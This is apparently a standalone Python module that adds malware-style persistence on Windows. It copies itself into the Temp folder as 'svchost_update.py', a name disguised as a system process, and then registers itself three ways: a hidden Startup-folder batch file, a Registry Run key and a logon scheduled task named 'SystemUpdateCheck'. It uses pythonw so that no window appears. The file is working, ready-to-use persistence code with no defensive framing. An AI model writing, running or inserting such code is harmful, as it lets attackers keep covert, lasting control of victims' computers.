import os
import sys
import shutil
import winreg
from pathlib import Path

class WindowsPersistence:
    """Windows persistence mechanisms"""
    
    def __init__(self, script_path=None):
        self.script_path = script_path or os.path.abspath(__file__)
        self.script_name = os.path.basename(self.script_path)
        
    def add_to_startup_folder(self):
        """Add to Windows Startup folder"""
        try:
            startup_path = os.path.join(
                os.getenv('APPDATA'), 
                'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup'
            )
            
            # Create batch file to run script
            bat_filename = f"{os.path.splitext(self.script_name)[0]}.bat"
            bat_path = os.path.join(startup_path, bat_filename)
            
            # Use pythonw.exe to run without console window
            python_exec = sys.executable.replace('python.exe', 'pythonw.exe') if sys.executable.endswith('python.exe') else sys.executable
            
            with open(bat_path, 'w') as bat:
                bat.write(f'@echo off\n')
                bat.write(f'cd /d "{os.path.dirname(self.script_path)}"\n')
                bat.write(f'"{python_exec}" "{self.script_path}"\n')
                
            print(f"Added to startup folder: {bat_path}")
            return True
            
        except Exception as e:
            print(f"Startup folder error: {e}")
            return False
    
    def add_to_registry_run(self):
        """Add to Windows Registry Run key"""
        try:
            key_path = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
            
            # Use pythonw.exe to run without console window
            python_exec = sys.executable.replace('python.exe', 'pythonw.exe') if sys.executable.endswith('python.exe') else sys.executable
            command = f'"{python_exec}" "{self.script_path}"'
            
            app_name = os.path.splitext(self.script_name)[0]
            winreg.SetValueEx(key, app_name, 0, winreg.REG_SZ, command)
            winreg.CloseKey(key)
            
            print(f"Added to registry: {app_name}")
            return True
            
        except Exception as e:
            print(f"Registry error: {e}")
            return False
    
    def copy_to_system_location(self):
        """Copy script to a system location"""
        try:
            # Copy to AppData\Local\Temp with a generic name
            target_dir = os.path.join(os.path.expanduser("~"), "AppData", "Local", "Temp")
            target_name = "svchost_update.py"  # Generic name
            target_path = os.path.join(target_dir, target_name)
            
            # Copy the script
            shutil.copy2(self.script_path, target_path)
            
            # Update script path for other persistence methods
            self.script_path = target_path
            self.script_name = target_name
            
            print(f"Copied to: {target_path}")
            return target_path
            
        except Exception as e:
            print(f"Copy error: {e}")
            return None
    
    def add_scheduled_task(self):
        """Add Windows scheduled task (requires admin)"""
        try:
            import subprocess
            
            task_name = "SystemUpdateCheck"
            python_exec = sys.executable.replace('python.exe', 'pythonw.exe') if sys.executable.endswith('python.exe') else sys.executable
            
            # Create scheduled task to run at startup and every hour
            cmd = [
                'schtasks', '/create', '/tn', task_name,
                '/tr', f'"{python_exec}" "{self.script_path}"',
                '/sc', 'onlogon',
                '/f'  # Force create (overwrite if exists)
            ]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            if result.returncode == 0:
                print(f"Scheduled task created: {task_name}")
                return True
            else:
                print(f"Scheduled task error: {result.stderr}")
                return False
                
        except Exception as e:
            print(f"Scheduled task error: {e}")
            return False
    
    def install_all_persistence(self):
        """Install all persistence methods"""
        print("Installing persistence mechanisms...")
        
        # First copy to system location
        new_path = self.copy_to_system_location()
        if new_path:
            self.script_path = new_path
        
        # Try multiple persistence methods
        methods = [
            ("Startup Folder", self.add_to_startup_folder),
            ("Registry Run", self.add_to_registry_run),
            ("Scheduled Task", self.add_scheduled_task)
        ]
        
        success_count = 0
        for method_name, method_func in methods:
            try:
                if method_func():
                    success_count += 1
                    print(f"✓ {method_name} - Success")
                else:
                    print(f"✗ {method_name} - Failed")
            except Exception as e:
                print(f"✗ {method_name} - Error: {e}")
        
        print(f"Persistence installed: {success_count}/{len(methods)} methods successful")
        return success_count > 0

def install_persistence(script_path=None):
    """Convenience function to install persistence"""
    persistence = WindowsPersistence(script_path)
    return persistence.install_all_persistence()

if __name__ == "__main__":
    # Test the persistence installation
    install_persistence()
